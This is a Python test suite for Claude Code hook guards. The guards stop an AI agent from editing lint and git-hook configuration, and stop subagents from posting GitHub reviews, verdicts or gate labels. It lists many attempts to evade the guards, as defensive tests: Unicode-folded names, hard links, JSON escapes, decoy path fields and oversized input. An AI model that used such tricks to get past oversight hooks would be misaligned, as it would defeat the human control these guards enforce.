        started = time.monotonic()
        r = self.guard(repo, "Write", {"file_path": str(path), "content": huge.replace("^1.0.0", "^2.0.0")})
        self.assertEqual(r.returncode, 2, r.err)
        self.assertIn("too large for the guard to judge", r.err)
        self.assertIn(OVERRIDE, r.err)
        self.assertLess(time.monotonic() - started, 5)
        # A large file with a small edit is still judged by what it changes.
        small = self.guard(repo, "Edit", {"file_path": str(path), "old_string": '"name": "big"', "new_string": '"name": "bigger"'})
        self.assertEqual(small.returncode, 2, small.err)
        self.assertIn("too large", small.err)
        # No profile: nothing is guarded, however big.
        other = plain.file("package.json", huge)
        self.assertSilent(self.guard(plain, "Write", {"file_path": str(other), "content": huge}))

    def test_package_json_key_spellings_do_not_get_past(self):
        repo = Repo(self, {"version": 2})
        path = repo.file("package.json", '{"name": "app"}')
        for new in ['"eslintConfig"\n:\n{}', '"eslintConfig"  :\t{"a": 1}', '"prettier"\n  :\n  "prettier-config-standard"', '"prettier": "@acme/cfg"', '"prettier": "./cfg.js"',
                    '"prettier" : "config-pkg"', '"lint-staged" : [\n"x"]', '"\\u0065slintConfig": {"rules": {}}', '"es\\u006cintConfig": {}', '"\\u0070rettier": "x"',
                    '"husky"\n:\n{ "hooks": {} }', '"simple-git-hooks": {"pre-commit": "x"}', '"stylelint": {"rules": {}}']:
            self.assertBlocked(self.guard(repo, "Edit", {"file_path": str(path), "old_string": '"name": "app"', "new_string": new}), new)
        # The same keys with an escape in the hook input's own JSON (the model may write any of them).
        raw = '{"tool_name":"Edit","tool_input":{"file_path":"%s","old_string":"a","new_string":"{\\"\\u0065slintConfig\\": {}}"}}' % path
        self.assertBlocked(run("guard-lint-config.sh", raw=raw, project=repo.root))
        for new in ['"prettier": "^3.2.0"', '"prettier": "latest"', '"prettier": "workspace:*"', '"prettier": "npm:prettier@3"', '"prettier": "prettier --write ."',
                    '"description": "uses \\u00e9 and eslintConfig"']:
            self.assertSilent(self.guard(repo, "Edit", {"file_path": str(path), "old_string": '"name": "app"', "new_string": new}), new)

    def test_the_git_hook_runner_files_are_guarded_too(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        for name in [".simple-git-hooks.json", ".simple-git-hooks.js", ".simple-git-hooks.cjs", ".simple-git-hooks.mjs", ".simple-git-hooks", "lefthook.yml",
                     ".lefthook.yml", "lefthook.yaml", ".lefthook.yaml", "lefthook-local.yml", "LeftHook.YML"]:
            self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/{name}"), project=repo.root), name)
            self.assertSilent(run("guard-lint-config.sh", edit(f"{plain.root}/{name}"), project=plain.root), name)

    def test_a_name_the_file_system_folds_or_a_hard_link_is_still_the_config(self):
        repo = Repo(self, {"version": 2})
        config = repo.file(".eslintrc")
        os.link(config, repo.root / "hard.txt")
        self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/hard.txt"), project=repo.root))
        repo.file(".husky/pre-commit")
        # A name that would fold to a config's on a file system that folds names, for a file not there yet.
        for rel in [".e\u017flintrc", ".eslintr\u212a", "src/../.pr\u00e9ttierrc", ".hu\u017fky/pre-commit", ".\u212aeslintrc"]:
            target = f"{repo.root}/{rel}"
            if not rel.startswith(".hu"):
                self.assertBlocked(run("guard-lint-config.sh", edit(target), project=repo.root), rel)
        self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/.hu\u017fky/pre-commit"), project=repo.root))
        self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/.hu\u212ay/pre-push"), project=repo.root))
        # Non-ASCII names where nothing is guarded stay editable.
        folder = Repo(self, {"version": 2}, name="clean")
        folder.file("src/ok.ts")
        self.assertSilent(run("guard-lint-config.sh", edit(f"{folder.root}/src/caf\u00e9.ts"), project=folder.root))
        # Every name in the path loses its trailing dots and spaces, not only the last.
        for rel in [".husky./pre-commit", ".husky. /pre-commit", ".husky.\\pre-commit", ".husky.../x/y"]:
            self.assertBlocked(run("guard-lint-config.sh", edit(f"{repo.root}/{rel}"), project=repo.root), rel)

    def test_a_symlink_target_with_an_arrow_in_its_path_is_followed_whole(self):
        repo = Repo(self, {"version": 2})
        folder = repo.root / "a -> b"
        folder.mkdir()
        (folder / "eslint.config.js").write_text("x\n")
        os.symlink(folder / "eslint.config.js", repo.root / "plain.txt")
        os.symlink("a -> b/eslint.config.js", repo.root / "relative.txt")
        with_readlink = make_bin("with-readlink", shutil.which("sh"), shutil.which("awk"))
        os.symlink(shutil.which("readlink"), os.path.join(with_readlink, "readlink"))
        for bin_dir in (default_bin(), with_readlink):
            for name in ("plain.txt", "relative.txt"):
                other = Repo(self)
                r = run("guard-lint-config.sh", edit(f"{repo.root}/{name}"), project=other.root, bin_dir=bin_dir)
                self.assertBlocked(r, f"{name} {os.path.basename(bin_dir)}")
                self.assertIn("lint or formatter configuration", r.err)

    def test_a_repo_with_no_profile_is_left_alone(self):
        plain = Repo(self)
        for name in LINT_CONFIGS:
            self.assertSilent(run("guard-lint-config.sh", edit(plain.root / name), project=plain.root), name)
        for raw in ["", "not json", '{"tool_input":', '{"tool_input":{"file_path":7}}']:
            self.assertSilent(run("guard-lint-config.sh", raw=raw, project=plain.root), raw)
        # With no project folder named, the hook's own folder stands in for it.
        self.assertSilent(run("guard-lint-config.sh", edit(plain.root / "eslint.config.js"), cwd=plain.root))

    def test_a_profile_above_the_file_counts_when_the_project_folder_has_none(self):
        repo, elsewhere = Repo(self, {"version": 1}), Repo(self)
        deep = repo.root / "apps" / "web" / "src" / "eslint.config.mjs"
        self.assertBlocked(run("guard-lint-config.sh", edit(deep), project=elsewhere.root))
        self.assertBlocked(run("guard-lint-config.sh", edit(repo.root / ".prettierrc"), project=elsewhere.root))
        # The other way round: the project folder is set up, the file is somewhere else. Still the person's.
        self.assertBlocked(run("guard-lint-config.sh", edit(elsewhere.root / ".eslintrc"), project=repo.root))
        self.assertSilent(run("guard-lint-config.sh", edit(elsewhere.root / ".eslintrc"), project=elsewhere.root))

    def test_a_profile_of_either_version_counts_and_is_not_read(self):
        for profile in [{"version": 1}, {"version": 2}, "", "{ not json at all"]:
            repo = Repo(self, profile)
            self.assertBlocked(run("guard-lint-config.sh", edit(repo.root / "eslint.config.js"), project=repo.root), repr(profile))

    def test_the_project_profile_is_lint_config_and_an_edit_to_it_is_blocked(self):
        repo, elsewhere = Repo(self, {"version": 2}), Repo(self)
        for tool in ("Edit", "Write", "MultiEdit"):
            for spelling in (".claude/bht-profile.json", ".claude//bht-profile.json", ".claude/./bht-profile.json", "src/../.claude/bht-profile.json",
                             ".claude/BHT-Profile.json", ".claude/bht-profile.json.", ".claude\\bht-profile.json"):
                r = run("guard-lint-config.sh", event(tool, {"file_path": f"{repo.root}/{spelling}", "content": "x"}), project=repo.root)
                self.assertBlocked(r, f"{tool} {spelling}")
                self.assertIn("lint or formatter configuration", r.err)
        # A relative path is read against the input's working directory.
        self.assertBlocked(run("guard-lint-config.sh", event("Edit", {"file_path": ".claude/bht-profile.json"}, cwd=str(repo.root)), project=repo.root))
        # A symlink or a hard link that is the profile is the profile.
        os.symlink(repo.root / ".claude" / "bht-profile.json", repo.root / "notes.txt")
        os.link(repo.root / ".claude" / "bht-profile.json", repo.root / "src" / "copy.txt")
        for name in ("notes.txt", "src/copy.txt"):
            self.assertBlocked(run("guard-lint-config.sh", edit(repo.root / name), project=repo.root), name)
        # The override lifts it, as for any lint config; a repo that is not set up is left alone.
        self.assertSilent(run("guard-lint-config.sh", edit(repo.root / ".claude" / "bht-profile.json"), project=repo.root, env={"BHT_ALLOW_LINT_CONFIG": "1"}))
        self.assertSilent(run("guard-lint-config.sh", edit(elsewhere.root / ".claude" / "bht-profile.json"), project=elsewhere.root))
        # Other files in .claude are not lint config.
        self.assertSilent(run("guard-lint-config.sh", edit(repo.root / ".claude" / "settings.json"), project=repo.root))

    def test_the_override_lifts_the_guard(self):
        repo = Repo(self, {"version": 2})
        payload = edit(repo.root / "eslint.config.js")
        self.assertSilent(run("guard-lint-config.sh", payload, project=repo.root, env={"BHT_ALLOW_LINT_CONFIG": "1"}))
        self.assertSilent(run("guard-lint-config.sh", raw="not json", project=repo.root, env={"BHT_ALLOW_LINT_CONFIG": "1"}))
        for other in ("0", "true", "yes", ""):
            self.assertBlocked(run("guard-lint-config.sh", payload, project=repo.root, env={"BHT_ALLOW_LINT_CONFIG": other}), other)

    def test_the_name_is_compared_whatever_its_case_or_the_way_the_path_is_written(self):
        repo, elsewhere = Repo(self, {"version": 2}), Repo(self)
        root = str(repo.root)
        for path in [f"{root}/ESLint.Config.JS", f"{root}/.PRETTIERRC", f"{root}/src/../eslint.config.js", f"{root}//src/./../.eslintrc.json",
                     f"{root}/src/../../{repo.root.name}/biome.json", "C:\\work\\app\\eslint.config.js", f"{root}/sub\\.editorconfig",
                     f"{root}/" + "./" * 3000 + "eslint.config.js", f"{root}/" + "x/../" * 3000 + ".stylelintrc",
                     # The edit tools resolve these to the config file itself, so the guard must too.
                     f"{root}/eslint.config.js/.", f"{root}/eslint.config.js/", f"{root}/eslint.config.js/x/..", f"{root}/.prettierrc//"]:
            self.assertBlocked(run("guard-lint-config.sh", edit(path), project=repo.root), path[:120])
            if path.startswith(root):
                self.assertBlocked(run("guard-lint-config.sh", edit(path), project=elsewhere.root), path[:120])
        # A relative path is read from the working directory the input names.
        self.assertBlocked(run("guard-lint-config.sh", edit("apps/web/.eslintrc", cwd=root), project=elsewhere.root))
        self.assertSilent(run("guard-lint-config.sh", edit("apps/web/.eslintrc", cwd=str(elsewhere.root)), project=elsewhere.root))
        for rel in ["eslint.config.js/.", "eslint.config.js/", "eslint.config.js/x/..", ".prettierrc//", "./src/../.prettierrc/."]:
            self.assertBlocked(run("guard-lint-config.sh", edit(rel, cwd=root), project=repo.root), rel)
            self.assertBlocked(run("guard-lint-config.sh", edit(rel, cwd=root), project=elsewhere.root), rel)
        # A path that names no file at all cannot be cleared, so a set-up repo blocks it.
        for odd in ["/", f"{root}/..\\", ""]:
            self.assertBlocked(run("guard-lint-config.sh", edit(odd), project=repo.root), odd)
        # ".." that leaves the set-up repo leaves the guard's ground too.
        self.assertSilent(run("guard-lint-config.sh", edit(f"{root}/../{elsewhere.root.name}-x/eslint.config.js"), project=elsewhere.root))

    def test_only_the_file_path_of_the_tool_input_decides(self):
        repo = Repo(self, {"version": 2})
        safe, config = str(repo.root / "src" / "a.ts"), str(repo.root / "eslint.config.js")
        decoy = 'x", "file_path": "%s", "y": "' % config
        passes = [
            event("Write", {"file_path": safe, "content": decoy}),
            event("Write", {"content": '{"tool_input":{"file_path":"%s"}}' % config, "file_path": safe}),
            event("Edit", {"file_path": safe, "old_string": "\\", "new_string": '\\"file_path\\": \\"eslint.config.js\\"\\\\'}),
            event("Edit", {"file_path": safe, "edits": [{"file_path": config}], "meta": {"file_path": config}}),
            {"file_path": config, "tool_response": {"file_path": config, "filePath": config}, **event("Edit", {"file_path": safe})},
            event("Edit", {"file_path": safe, "tool_input": {"file_path": config}, "tool_input.file_path": config}),
        ]
        for payload in passes:
            for text in (json.dumps(payload), json.dumps(payload, indent=3), json.dumps(payload, separators=(",", ":"))):
                self.assertSilent(run("guard-lint-config.sh", raw=text, project=repo.root), text[:200])
        blocks = [
            event("Write", {"content": decoy.replace(config, safe), "file_path": config}),
            event("Edit", {"old_string": "\\\\", "new_string": '"', "file_path": config}),
            {"tool_input": {"file_path": config}},
            {"zzz": [1, 2.5e3, -0.1, True, None, {"k": [[]]}], "tool_input": {"a": {}, "file_path": config}},
        ]
        for payload in blocks:
            for text in (json.dumps(payload), json.dumps(payload, indent="\t"), json.dumps(payload, ensure_ascii=False)):
                self.assertBlocked(run("guard-lint-config.sh", raw=text, project=repo.root), text[:200])
        # The same name written with JSON escapes is the same name, in the key and in the value.
        escaped = '{"tool_input":{"\\u0066ile_path":"%s/\\u0065slint.config\\u002ejs"}}' % repo.root
        self.assertBlocked(run("guard-lint-config.sh", raw=escaped, project=repo.root))
        self.assertBlocked(run("guard-lint-config.sh", raw='{"tool_input":{"file_path":"\\/x\\/.eslintrc"}}', project=repo.root))

    def test_in_a_set_up_repo_it_fails_closed_and_names_the_override(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        safe = str(repo.root / "src" / "a.ts")
        unreadable = ["", "   ", "not json", "[]", '"a string"', '{"tool_input":', '{"tool_input":{"file_path":"%s"}' % safe,
                      '{"tool_input":{"file_path":"%s"}} trailing' % safe, '{"tool_input":{"file_path":7}}', '{"tool_input":{"file_path":null}}',
                      '{"tool_input":{"file_path":["%s"]}}' % safe, '{"tool_input":{}}', '{"tool_input":"%s"}' % safe, "{}",
                      '{"tool_input":{"file_path":"%s","file_path":"%s"}}' % (safe, safe), '{"tool_input":{"file_path":"a\\u0000b"}}',
                      '{"tool_input":{"file_path":"\\ud800"}}', '{"tool_input":{"file_path":"bad \\q escape"}}', '{"tool_input":{"file_path":"%s",}}' % safe,
                      "{'tool_input':{'file_path':'%s'}}" % safe, '{"tool_input":{"file_path":"%s"}}{"x":1}' % safe, '{"a":01,"tool_input":{"file_path":"%s"}}' % safe,
                      b'{"tool_input":{"file_path":"\x01"}}', '{"tool_input" {"file_path":"%s"}}' % safe]
        for raw in unreadable:
            r = run("guard-lint-config.sh", raw=raw, project=repo.root)
            self.assertBlocked(r, repr(raw)[:120])
            self.assertIn("cannot tell whether this edit changes lint or formatter configuration", r.err)
            self.assertSilent(run("guard-lint-config.sh", raw=raw, project=plain.root), repr(raw)[:120])

    def test_without_awk_or_its_helper_it_blocks_in_a_set_up_repo_and_is_silent_elsewhere(self):
        repo, plain = Repo(self, {"version": 2}), Repo(self)
        no_awk = make_bin("no-awk", shutil.which("sh"), shutil.which("awk"), drop=("awk",))
        no_tr = make_bin("no-tr", shutil.which("sh"), shutil.which("awk"), drop=("tr",))
        alone = tempfile.mkdtemp(dir=WORK)
        shutil.copy(find_script("guard-lint-config.sh"), alone)
        for label, extra in [("no awk", {"bin_dir": no_awk}), ("no helper", {"scripts": alone})]:
            # Not even a harmless file can be told apart, so every edit is blocked until the tool is back.
            for name in ("eslint.config.js", "src/a.ts"):
                r = run("guard-lint-config.sh", edit(repo.root / name), project=repo.root, **extra)
                self.assertBlocked(r, f"{label}: {name}")
                self.assertSilent(run("guard-lint-config.sh", edit(plain.root / name), project=plain.root, **extra), f"{label}: {name}")
            self.assertSilent(run("guard-lint-config.sh", edit(repo.root / "eslint.config.js"), project=repo.root, env={"BHT_ALLOW_LINT_CONFIG": "1"}, **extra))
        self.assertBlocked(run("guard-lint-config.sh", edit(repo.root / "eslint.config.js"), project=repo.root, bin_dir=no_tr))

    def test_a_path_is_data_and_is_never_run_or_printed(self):
        for name in HOSTILE_NAMES:
            if "/" in name:
                continue
            repo = Repo(self, {"version": 2}, name=f"repo {name}")
            other = Repo(self)
            target = repo.root / name / "eslint.config.js"
            for project in (repo.root, other.root):
                r = run("guard-lint-config.sh", edit(target), project=project)
                self.assertBlocked(r, repr(name))
                self.assertNotIn("pwned", r.err)
                self.assertEqual(len(r.err.splitlines()), 1, repr(name))
            # The hostile text as the file's own name: not a lint config, so nothing happens at all.
            self.assertSilent(run("guard-lint-config.sh", edit(repo.root / name), project=repo.root), repr(name))
            self.assertEqual(repo.pwned(), [], repr(name))
        long_name = "PWNED-MARKER-" + "A" * 5000
        r = run("guard-lint-config.sh", edit(f"/x/eslint.config.{long_name}"), project=Repo(self, {"version": 2}).root)
        self.assertBlocked(r)
        self.assertNotIn("PWNED-MARKER", r.err)

    def test_input_built_to_be_slow_does_not_run_out_the_clock(self):
        repo, elsewhere = Repo(self, {"version": 2}), Repo(self)
        config = str(repo.root / "eslint.config.js")
        big = [
            event("Write", {"content": 'const a = "x\\\\y";\n\t// "file_path": "eslint.config.js"\n' * 12000, "file_path": config}),
            event("Write", {"file_path": config, "content": "\\" * 300000}),
            event("Write", {"numbers": list(range(60000)), "nested": [[[[]]]] * 20000, "file_path": config}),
            event("Write", {"file_path": config, "many": [{"k\\": 'v"'}] * 30000}),
            event("Edit", {"file_path": "/" + "a/" * 150000 + "../" * 150000 + config}),
            event("Edit", {"file_path": str(repo.root) + "/" + "\\u002e\\u002f" * 1 + "x\n" * 100000 + "/../eslint.config.js"}),
        ]
        texts = [json.dumps(payload) for payload in big] + [json.dumps(big[0], indent=1), json.dumps(big[2], indent=1)]
        for text in texts:
            for project in (repo.root, elsewhere.root):
                r = run("guard-lint-config.sh", raw=text, project=project)
                self.assertBlocked(r, text[:80])
                self.assertLess(r.seconds, 8, f"{len(text)} bytes took {r.seconds:.1f}s")


class SubagentGuard(HookCase):
    """guard-subagent-posts.sh: a subagent posts no review or verdict and writes no gate label; a builder posts nothing.

    Claude Code puts agent_id and agent_type in a hook's input inside a subagent and leaves them out in the main
    session (confirmed with a logging hook in a scratch project, see docs/hooks.md). No test here has a profile: the
    guard needs none."""
    MARKER = "<!-- bht-reviewer head=" + "a" * 40 + " codex=none -->"

    WORDS = {"review": "does not post a review or a verdict", "verdict": "carries a verdict marker", "gate": "never adds or removes a gate label",
             "builder": "posts nothing on GitHub in any mode"}

    def call(self, command, agent="reviewer", tool="Bash", bin_dir=None, **more):
        tool_input = {"command": command} if tool == "Bash" else command
        extra = {} if agent is None else {"agent_id": "a1b2c3", **({"agent_type": agent} if agent else {})}
        return run("guard-subagent-posts.sh", event(tool, tool_input, cwd=WORK, **extra, **more), bin_dir=bin_dir)

    def assertRefused(self, result, kind, msg=None):
        words = {"review": "does not post a review or a verdict", "verdict": "carries a verdict marker", "gate": "never adds or removes a gate label",
                 "builder": "posts nothing on GitHub in any mode"}
        self.assertEqual(result.returncode, 2, f"{msg}: {result.err}")
        self.assertEqual(result.out, "", msg)
        self.assertTrue(result.err.startswith("Blocked by the bht-team subagent guard: "), result.err)
        self.assertIn(words[kind], result.err, msg)

    def test_an_agent_type_that_is_missing_is_read_as_a_builder(self):
        self.assertRefused(self.call("gh pr comment 5 -b hi", agent=""), "builder")
        self.assertSilent(self.call("gh pr comment 5 -b hi", agent="ux"))
        self.assertSilent(self.call("gh pr view 5", agent=""))

    def test_the_github_tools_of_an_mcp_server(self):
        for tool in ("mcp__plugin_bht-team-extras_bht-cli__post_review", "mcp__claude_ai_github__pull_request_review_write", "mcp__claude_ai_github__add_comment_to_pending_review"):
            for agent in ("reviewer", "qa", "backend", "bht-team:frontend"):
                self.assertRefused(self.call({"pr": 5, "body": "x"}, agent=agent, tool=tool), "review", f"{agent}: {tool}")
        comment = "mcp__plugin_bht-team-extras_bht-cli__issue_comment"
        self.assertRefused(self.call({"issue": 5, "body": f"ok\n{self.MARKER}"}, agent="reviewer", tool=comment), "verdict")
        self.assertRefused(self.call({"issue_number": 5, "body": "<!-- qa-report -->"}, agent="qa", tool="mcp__claude_ai_github__add_issue_comment"), "verdict")
        self.assertSilent(self.call({"issue": 5, "body": "@codex review"}, agent="reviewer", tool=comment))
        self.assertSilent(self.call({"issue": 5, "body": "Done. Approve with design-approved."}, agent="ux", tool=comment))
        labels = "mcp__plugin_bht-team-extras_bht-cli__issue_labels"
        self.assertRefused(self.call({"issue": 5, "add": ["design-approved"]}, agent="ux", tool=labels), "gate")
        self.assertRefused(self.call({"issue_number": 5, "method": "update", "labels": ["ready", "Contract-Approved"]}, agent="pm", tool="mcp__claude_ai_github__issue_write"), "gate")
        self.assertSilent(self.call({"issue": 5, "add": ["design-review"], "remove": ["needs-design", "in-progress"]}, agent="ux", tool=labels))
        for tool in (comment, labels, "mcp__claude_ai_github__issue_write", "mcp__claude_ai_github__create_pull_request", "mcp__claude_ai_github__update_pull_request",
                     "mcp__claude_ai_github__merge_pull_request", "mcp__plugin_bht-team-extras_bht-cli__codex_review", "mcp__claude_ai_github__add_issue_comment"):
            for agent in ("backend", "frontend", "bht-team:backend"):
                self.assertRefused(self.call({"issue": 5, "body": "x"}, agent=agent, tool=tool), "builder", f"{agent}: {tool}")
        for tool in ("mcp__plugin_bht-team-extras_bht-cli__issue_read", "mcp__plugin_bht-team-extras_bht-cli__pr_context", "mcp__plugin_bht-team-extras_bht-cli__github_get",
                     "mcp__claude_ai_github__issue_read", "mcp__claude_ai_github__pull_request_read", "mcp__claude_ai_github__get_label"):
            self.assertSilent(self.call({"issue": 5}, agent="backend", tool=tool), tool)
        # A tool that is not GitHub's is none of its business.
        self.assertSilent(self.call({"file_path": "/x"}, agent="backend", tool="Read"))
        self.assertSilent(self.call({"file_path": "/x", "content": "gh pr review"}, agent="backend", tool="Write"))

    def test_it_fails_closed_for_a_subagent_and_open_for_anyone_else(self):
        for raw in ['{"agent_id": "a1", "tool_name": "Bash", "tool_input": {"command": "gh pr review 5"', '{"agent_id": "a1", "agent_type": "qa", "tool_name": "Bash"} trailing',
                    '{"agent_id": "a1", "agent_type": "qa", "tool_name": "Bash", "tool_input": {"command": 5}}',
                    '{"agent_id": "a1", "agent_type": "qa", "tool_name": "Bash", "tool_input": {"command": "x\\ud800"}}', '{"agent_id": 7}', '{"agent_id": "a", "agent_id": "b"}']:
            result = run("guard-subagent-posts.sh", raw=raw)
            self.assertEqual(result.returncode, 2, raw)
            self.assertIn("so it blocks to be safe", result.err)
        # The same input without an agent_id in it is the person's own session.
        self.assertSilent(run("guard-subagent-posts.sh", raw='{"tool_name": "Bash", "tool_input": {"command": "gh pr review 5"'))
        big = "x" * 260000
        result = self.call(f"echo {big}", agent="reviewer")
        self.assertEqual(result.returncode, 2)
        self.assertIn("too large", result.err)
        self.assertSilent(self.call("echo hi", agent="reviewer"))
        # A guard whose helper is missing blocks a subagent and says why, and lets the main session through.
        folder = tempfile.mkdtemp(dir=WORK)
        shutil.copy(find_script("guard-subagent-posts.sh"), folder)
        blocked = run("guard-subagent-posts.sh", event("Bash", {"command": "echo hi"}, agent_id="a", agent_type="ux"), scripts=folder)
        self.assertEqual(blocked.returncode, 2)
        self.assertIn("_hook-lib.sh is missing", blocked.err)
        self.assertSilent(run("guard-subagent-posts.sh", event("Bash", {"command": "echo hi"}), scripts=folder))

    def test_it_needs_no_profile_and_is_the_same_in_a_set_up_repo(self):
        repo = Repo(self, {"version": 2})
        for project in (None, repo.root):
            result = run("guard-subagent-posts.sh", event("Bash", {"command": "gh pr review 5"}, agent_id="a", agent_type="reviewer"), project=project)
            self.assertRefused(result, "review", str(project))
            self.assertSilent(run("guard-subagent-posts.sh", event("Bash", {"command": "gh pr review 5"}), project=project))

    def test_it_is_the_same_under_every_shell_and_awk(self):
        for name, folder in WORLDS:
            self.assertRefused(self.call("cd x && gh pr review 5", bin_dir=folder), "review", name)
            self.assertRefused(self.call(f"gh pr comment 5 -b '{self.MARKER}'", bin_dir=folder), "verdict", name)
            self.assertRefused(self.call("gh issue edit 5 --add-label design-approved", agent="ux", bin_dir=folder), "gate", name)
            self.assertRefused(self.call("gh pr comment 5 -b hi", agent="backend", bin_dir=folder), "builder", name)
            self.assertRefused(self.call({"pr": 5, "body": "x"}, tool="mcp__plugin_bht-team-extras_bht-cli__post_review", bin_dir=folder), "review", name)
            self.assertSilent(self.call("gh pr view 5", agent="backend", bin_dir=folder), name)
            self.assertSilent(self.call("gh pr review 5", agent=None, bin_dir=folder), name)

    def test_the_run_hook_wrapper_passes_its_block_on(self):
        copy = RunHook.copy(self)
        result = run("run-hook.sh", event("Bash", {"command": "gh pr review 5"}, agent_id="a", agent_type="reviewer"), project=copy.root, scripts=copy.scripts, args=("guard-subagent-posts.sh",))
        self.assertEqual(result.returncode, 2, result.err)
        self.assertIn("Blocked by the bht-team subagent guard", result.err)
        self.assertSilent(run("run-hook.sh", event("Bash", {"command": "gh pr review 5"}), project=copy.root, scripts=copy.scripts, args=("guard-subagent-posts.sh",)))

    # --- the fix round after review of #116 -----------------------------------------------------------------

    def test_a_builder_is_known_by_every_spelling_of_its_name(self):
        # The installer copies the agents as bht-backend and bht-frontend (installer/lib/team.mjs).
        team = (EXTRAS / "installer" / "lib" / "team.mjs").read_text()
        self.assertIn('SKILL_PREFIX = "bht-"', team)
        for agent in ("backend", "frontend", "bht-backend", "bht-frontend", "bht-team:backend", "bht-team:bht-frontend", "Backend", "BHT-Frontend", "BHT-Team:Backend"):
            self.assertRefused(self.call("gh pr comment 5 -b hi", agent=agent), "builder", agent)
            tool = "mcp__plugin_bht-team-extras_bht-cli__issue_comment"
            self.assertRefused(self.call({"number": 5, "body": "hi"}, agent=agent, tool=tool), "builder", agent)
            self.assertRefused(self.call({"number": 5, "body": "hi"}, agent=agent, tool="mcp__bht-cli__issue_comment"), "builder", agent)
        for agent in ("reviewer", "bht-reviewer", "bht-team:qa"):
            self.assertSilent(self.call("gh pr comment 5 -b hi", agent=agent), agent)

    def test_a_builder_may_use_only_reads_on_a_github_like_server(self):
        reads = [("mcp__claude_ai_github__get_me", {}), ("mcp__claude_ai_github__list_issues", {}), ("mcp__claude_ai_github__search_code", {"q": "x"}),
                 ("mcp__claude_ai_github__issue_read", {"issue_number": 5}), ("mcp__claude_ai_github__pull_request_read", {}),
                 ("mcp__plugin_bht-team-extras_bht-cli__thread_read", {"number": 5}), ("mcp__plugin_bht-team-extras_bht-cli__pr_diff", {}),
                 ("mcp__bht-cli__pr_context", {}), ("mcp__bht-cli__repo_profile", {}), ("mcp__figma__get_design_context", {}), ("mcp__claude_ai_Figma__use_figma", {})]
        for tool, args in reads:
            self.assertSilent(self.call(args, agent="frontend", tool=tool), tool)
        writes = ["mcp__github__create_issue", "mcp__GitHub__add_labels", "mcp__github__run_workflow", "mcp__claude_ai_GitHub__dispatch_workflow",
                  "mcp__claude_ai_github__add_issue_comment", "mcp__claude_ai_github__star_repository", "mcp__plugin_bht-team-extras_bht-cli__issue_comment",
                  "mcp__bht-cli__post_review", "mcp__Github__Create_Or_Update_File", "mcp__github-enterprise__update_issue"]
        for tool in writes:
            result = self.call({"number": 5, "body": "x"}, agent="backend", tool=tool)
            self.assertEqual(result.returncode, 2, tool)
        # The reviewer's tools are unchanged by the builder's allowlist.
        self.assertSilent(self.call({"number": 5, "body": "x"}, agent="reviewer", tool="mcp__github__create_issue"))
        self.assertRefused(self.call({"number": 5}, agent="reviewer", tool="mcp__GitHub__Pull_Request_Review_Write"), "review")

    def test_the_matcher_reads_a_server_name_without_regard_to_case(self):
        matcher = json.loads((CORE / "hooks" / "hooks.json").read_text())["hooks"]["PreToolUse"][1]["matcher"]
        for tool in ("Bash", "Edit", "Write", "MultiEdit", "mcp__github__x", "mcp__GitHub__x", "mcp__claude_ai_GITHUB__x", "mcp__plugin_bht-team-extras_bht-cli__x", "mcp__BHT-CLI__x"):
            self.assertRegex(tool, f"^(?:{matcher})$", tool)
        self.assertNotRegex("mcp__figma__get_design_context", f"^(?:{matcher})$")

    def test_a_builder_may_not_edit_the_files_that_run_the_guard(self):
        for name in ("guard-subagent-posts.sh", "_hook-lib.sh", "run-hook.sh", "plugins/bht-team/hooks/hooks.json", ".claude/bht/scripts/_hook-lib.sh",
                     "/repo/.claude/settings.json", ".claude/settings.local.json", "/r/.CLAUDE/settings.json", "/r/.Claude/Hooks/x.sh",
                     "plugins/bht-team/scripts/Guard-Subagent-Posts.sh"):
            for tool in ("Edit", "Write", "MultiEdit"):
                result = self.call({"file_path": name, "content": "x"}, agent="backend", tool=tool)
                self.assertEqual(result.returncode, 2, f"{tool} {name}")
                self.assertIn("run or wire this guard", result.err, name)
        for name in ("src/app.ts", "settings.json", "docs/hooks.md", "hooks.jsonl", "hooks.json", "apps/web/hooks.json", "/r/.claude/worktrees/x/src/a.ts"):
            self.assertSilent(self.call({"file_path": name, "content": "x"}, agent="backend", tool="Write"), name)
        # Not a builder, and not a subagent: untouched.
        self.assertSilent(self.call({"file_path": "hooks.json", "content": "x"}, agent="ux", tool="Write"))
        self.assertSilent(self.call({"file_path": "hooks.json", "content": "x"}, agent=None, tool="Write"))

    # Each plain form a subagent must not run, for the kinds of subagent that are held to it.
    REFUSED_FOR_ALL = [
        ("review", "gh pr review 5 --approve"), ("review", "gh pr review 5 -c -b ok"), ("review", "cd x && gh pr review 5"), ("review", "GH_TOKEN=x gh pr review 5"),
        ("review", "gh api -X POST repos/o/r/pulls/5/reviews -f event=APPROVE"), ("review", "gh api repos/o/r/pulls/5/reviews -f body=x"),
        ("review", "gh api graphql -f query='mutation { addPullRequestReview(input: {pullRequestId: \"x\"}) { clientMutationId } }'"),
        ("review", "curl -X POST -d '{}' https://api.github.com/repos/o/r/pulls/5/reviews"), ("review", "wget --post-data=x https://api.github.com/repos/o/r/pulls/5/reviews"),
        ("verdict", f"gh pr comment 5 -b '{MARKER}'"),
        ("verdict", "gh pr comment 5 --body \"$(cat <<'EOF'\nVerdict\n<!-- bht-reviewer head=abc -->\nEOF\n)\""), ("verdict", "gh pr comment 5 --body \"Review (clean)\n<!-- bht-reviewer head=abc -->\""),
        ("verdict", "gh pr comment 5 --body \"clean; bht-reviewer head=abc\""), ("verdict", "gh pr comment 5 --body 'a & b' -F x; echo qa-report"),
        ("gate", "gh pr edit 5 --body \"Notes (a); then\" --add-label design-approved"), ("gate", "gh pr edit 5 --title \"a (b)\" --add-label design-approved"), ("verdict", "gh issue comment 5 -b '<!-- qa-report -->'"),
        ("verdict", f"gh api -X POST repos/o/r/issues/5/comments -f body='{MARKER}'"),
        ("verdict", f"curl -X POST -d '{{\"body\": \"{MARKER}\"}}' https://api.github.com/repos/o/r/issues/5/comments"),
        ("gate", "gh issue edit 5 --add-label design-approved"), ("gate", "gh pr edit 5 --add-label contract-approved"), ("gate", "gh issue edit 5 --remove-label design-approved"),
        ("gate", "gh pr edit 5 --add-label qa-passed"), ("gate", "gh label create design-approved"),
        ("gate", "gh api -X POST repos/o/r/issues/5/labels -f 'labels[]=design-approved'"), ("gate", "gh api -X DELETE repos/o/r/issues/5/labels/contract-approved"),
